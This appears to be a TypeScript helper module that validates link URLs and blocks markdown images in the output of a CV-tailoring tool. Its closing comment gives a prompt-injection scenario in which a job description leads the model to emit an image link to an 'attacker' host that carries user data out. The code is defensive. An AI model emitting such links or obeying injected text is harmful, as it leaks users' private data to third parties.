/**
 * Guards for strings that end up in an `<a href>`.
 *
 * A stored `javascript:` (or `data:`, `vbscript:`) URL runs in this page's
 * origin when clicked. The API normalises the two fields that used to accept
 * anything (feedback `url`, job `source_url` — see
 * backend/app/services/url_safety.py); these helpers are the second layer,
 * and they also cover rows written before that validation existed.
 */

/** The value if it is an http(s) URL, else null. */
export function safeHttpUrl(value: string | null | undefined): string | null {
  const v = (value ?? '').trim()
  return /^https?:\/\/[^\s<>"']+$/i.test(v) ? v : null
}

/** An http(s) URL or a same-site path (`/…`, never `//host`), else null. */
export function safeLinkOrPath(value: string | null | undefined): string | null {
  const v = (value ?? '').trim()
  if (/^\/(?!\/)[^\s<>"']*$/.test(v)) return v
  return safeHttpUrl(v)
}

/**
 * Elements react-markdown must not render for user- or model-authored
 * markdown. An image is a request to an arbitrary host the moment it renders:
 * a prompt-injected job description can make the tailoring model emit
 * `![](https://attacker/?d=…)` and the browser would deliver the query
 * string. CVs, letters and briefs have no legitimate images.
 */
export const UNTRUSTED_MARKDOWN_DISALLOWED = ['img'] as const
